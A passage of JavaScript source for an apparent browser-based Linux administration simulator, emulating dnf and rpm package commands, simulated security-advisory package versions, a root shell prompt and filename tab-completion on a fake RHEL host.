        c.lines(['', 'Transaction Summary', '================================================================================', 'Install  ' + fresh.length + ' Package' + (fresh.length > 1 ? 's' : ''), '', 'Total download size: ' + fresh.reduce((a, k) => a + Math.round(PKG[k].kb * 1.2), 0) + ' k', 'Installed size: ' + fresh.reduce((a, k) => a + Math.round(PKG[k].kb * 2.4), 0) + ' k']);
        const doIt = (e) => { e.out('Downloading Packages:'); for (const k of fresh) e.out(pad(pkgName(k, id) + '-' + PKG[k].v.rhel + '.x86_64.rpm', 60) + ' 1.1 MB/s | ' + Math.round(PKG[k].kb * 1.2) + ' kB     00:00'); e.out('Running transaction check'); e.out('Transaction check succeeded.'); e.out('Running transaction test'); e.out('Transaction test succeeded.'); e.out('Running transaction'); for (const k of fresh) e.out('  Installing       : ' + pad(pkgName(k, id) + '-' + PKG[k].v.rhel + '.x86_64', 56) + ' 1/1'); e.out('Installed products updated.'); e.out(''); e.out('Installed:'); e.out('  ' + fresh.map((k) => pkgName(k, id) + '-' + PKG[k].v.rhel + '.x86_64').join('  ')); e.out(''); e.out('Complete!'); dev.pkgs = (dev.pkgs || []).concat(fresh); };
        if (f.y || f.assumeyes) { doIt({ out: (t) => c.out(t) }); return; }
        c.out('Is this ok [y/N]: ');
        c.env.ctx.pending = (e2, ans) => { if (!/^y/i.test(ans.trim())) { e2.out('Operation aborted.'); return; } doIt(e2); };
        return;
      }
      const core = names.find((n) => /openssh|libvirt|qemu|kernel|systemd|bash|dnf|rpm/.test(n));
      if (core) { c.note('(bloqueado pelo NOC: remover ' + core + ' quebraria o host)'); c.code = 1; return; }
      const keys = names.map((n) => pkgByName(n, id)).filter((k) => k && installed(dev, k));
      c.lines(head);
      if (!keys.length) { c.lines(['No match for argument: ' + names[0], 'No packages marked for removal.', 'Dependencies resolved.', 'Nothing to do.', 'Complete!']); return; }
      const doIt = (e) => { dev.pkgs = (dev.pkgs || []).filter((k) => !keys.includes(k)); e.out('Running transaction'); for (const k of keys) e.out('  Erasing          : ' + pkgName(k, id) + '-' + PKG[k].v.rhel + '.x86_64'); e.out(''); e.out('Removed:'); e.out('  ' + keys.map((k) => pkgName(k, id) + '-' + PKG[k].v.rhel + '.x86_64').join('  ')); e.out(''); e.out('Complete!'); };
      c.lines(['Dependencies resolved.', 'Removing:', ...keys.map((k) => ' ' + pad(pkgName(k, id), 15) + ' x86_64  ' + PKG[k].v.rhel), '', 'Transaction Summary', 'Remove  ' + keys.length + ' Package']);
      if (f.y || f.assumeyes) { doIt({ out: (t) => c.out(t) }); return; }
      c.out('Is this ok [y/N]: ');
      c.env.ctx.pending = (e2, ans) => { if (!/^y/i.test(ans.trim())) { e2.out('Operation aborted.'); return; } doIt(e2); };
      return;
    }
    if (sub === 'info') { const k = pkgByName(pos[1] || '', id); if (!k) { c.lines(head); c.err('Error: No matching Packages to list'); c.code = 1; return; } return c.lines(head.concat([installed(dev, k) ? 'Installed Packages' : 'Available Packages', 'Name         : ' + pkgName(k, id), 'Version      : ' + PKG[k].v.rhel.split('-')[0], 'Release      : ' + PKG[k].v.rhel.split('-').slice(1).join('-'), 'Architecture : x86_64', 'Size         : ' + Math.round(PKG[k].kb * 1.2) + ' k', 'Repository   : ' + (installed(dev, k) ? '@System' : 'rhel-9-for-x86_64-appstream-rpms'), 'Summary      : provides ' + PKG[k].bins.join(', ')])); }
    if (sub === 'history') return c.lines(['Updating Subscription Management repositories.', 'ID     | Command line             | Date and time    | Action(s)      | Altered', '--------------------------------------------------------------------------------', '     1 |                          | 2024-04-18 11:24 | Install        |  412 EE']);
    if (sub === 'needs-restarting') return CMD['needs-restarting'](Object.assign(c, { args: pos.slice(1).concat(f.r ? ['-r'] : []) }));
    if (sub === 'clean') return c.lines(['Updating Subscription Management repositories.', '42 files removed']);
    return virshBaseLike(c, c.argv);
  };
  CMD.rpm = (c) => {
    const dev = c.env.dev;
    const SEC = DCT.sim.security;
    const vuln = (pkg) => SEC.ensure(c.env.state).advisories.some((a) => DCT.data.security.advisories[a.kind].pkg === pkg && SEC.hostStatus(c.env.state, a, dev.id) === 'vulnerable');
    const list = ['bash-5.1.8-9.el9.x86_64', 'kernel-' + LX().cur().kernel, 'libvirt-daemon-10.0.0-6.' + (vuln('libvirt-daemon-system') ? '6' : '7') + '.el9_4.x86_64', 'openssh-server-8.7p1-38.el9_4.' + (vuln('openssh-server') ? '1' : '4') + '.x86_64', 'qemu-kvm-8.2.0-11.el9_4.6.x86_64', 'systemd-252-32.el9_4.7.x86_64'].concat(Object.keys(PKG).filter((k) => installed(dev, k)).map((k) => pkgName(k, 'rhel') + '-' + PKG[k].v.rhel + '.x86_64'));
    if (c.args[0] === '-qa') { for (const p of list) c.out(p); return; }
    if (c.args[0] === '-q' && c.args[1]) { const p = list.find((x) => x.startsWith(c.args[1] + '-')); if (p) c.out(p); else { c.out('package ' + c.args[1] + ' is not installed'); c.code = 1; } return; }
    if (c.args[0] === '-qi' && c.args[1]) { const p = list.find((x) => x.startsWith(c.args[1] + '-')); if (!p) { c.out('package ' + c.args[1] + ' is not installed'); c.code = 1; return; } return c.lines(['Name        : ' + c.args[1], 'Version     : ' + p.slice(c.args[1].length + 1).split('-')[0], 'Release     : ' + p.slice(c.args[1].length + 1).split('-').slice(1).join('-').replace(/\.x86_64$/, ''), 'Architecture: x86_64', 'Vendor      : Red Hat, Inc.', 'Signature   : RSA/SHA256, Thu 18 Apr 2024, Key ID 199e2f91fd431d51']); }
    c.err('rpm: no operation specified');
  };

  // ---------------- Shell ----------------
  base.ownPipes = true;
  base.exec = function (env, argv, line) {
    const r = runLine(env, String(line || argv.join(' ')), 0);
    env.lines(r.out);
  };
  base.prompt = function (env) {
    const ctx = env.ctx;
    shState(env);
    const id = LF().distroId(env.dev);
    const host = T.hostName(env.dev);
    const cwd = ctx.cwd || '/root';
    const short = cwd === '/root' ? '~' : cwd.startsWith('/root/') ? '~' + cwd.slice(5) : cwd;
    if (id === 'rhel') return '[root@' + host + ' ' + (cwd === '/root' ? '~' : cwd === '/' ? '/' : cwd.split('/').pop()) + ']# ';
    return 'root@' + host + ':' + short + '# ';
  };
  base.complete = function (env, parts) {
    const sh = shState(env);
    const last = parts[parts.length - 1] || '';
    if (parts.length <= 1 && !last.includes('/')) {
      const set = new Set(Object.keys(CMD).concat([...RUN1], Object.keys(sh.aliases)));
      return [...set].filter((n) => /^[a-z]/i.test(n) && isCmd({ env }, n) || sh.aliases[n]);
    }
    const c0 = parts[0];
    const base0 = baseComplete.call(base, env, parts) || [];
    const fileCmd = ['cd', 'ls', 'cat', 'less', 'more', 'head', 'tail', 'grep', 'find', 'du', 'rm', 'cp', 'mv', 'stat', 'file', 'vi', 'vim', 'nano', 'touch', 'mkdir', 'rmdir', 'tree', 'sed', 'awk', 'wc', 'sort', 'chmod', 'chown', 'ln', 'source', '.', 'bash', 'sh', 'md5sum', 'sha256sum', 'qemu-img', 'tee', 'diff', 'readlink', 'realpath', 'nl', 'tac'];
    if (!last.includes('/') && !fileCmd.includes(c0)) return base0;
    try {
      const fs = LF().fs(env);
      const slash = last.lastIndexOf('/');
      const dirPart = slash >= 0 ? last.slice(0, slash + 1) : '';
      const dirAbs = fs.abs(env.ctx.cwd, dirPart || '.');
      const kids = fs.list(dirAbs) || [];
      const pre = last.slice(slash + 1);
      const out = kids.filter((k) => k.name.startsWith(pre) && (pre.startsWith('.') || !k.name.startsWith('.'))).filter((k) => c0 !== 'cd' || k.t === 'd' || (k.t === 'l' && fs.stat(k.path) && fs.stat(k.path).t === 'd')).map((k) => dirPart + k.name + (k.t === 'd' || (k.t === 'l' && fs.stat(k.path) && fs.stat(k.path).t === 'd') ? '/' : ''));
      return out.length ? out : base0;
    } catch (e) { return base0; }
  };

  T.bash = { PKG, runLine, lex, parse, installed, run1: (env, argv) => run1.call(base, env, argv, argv.join(' '), [argv]) };
})();
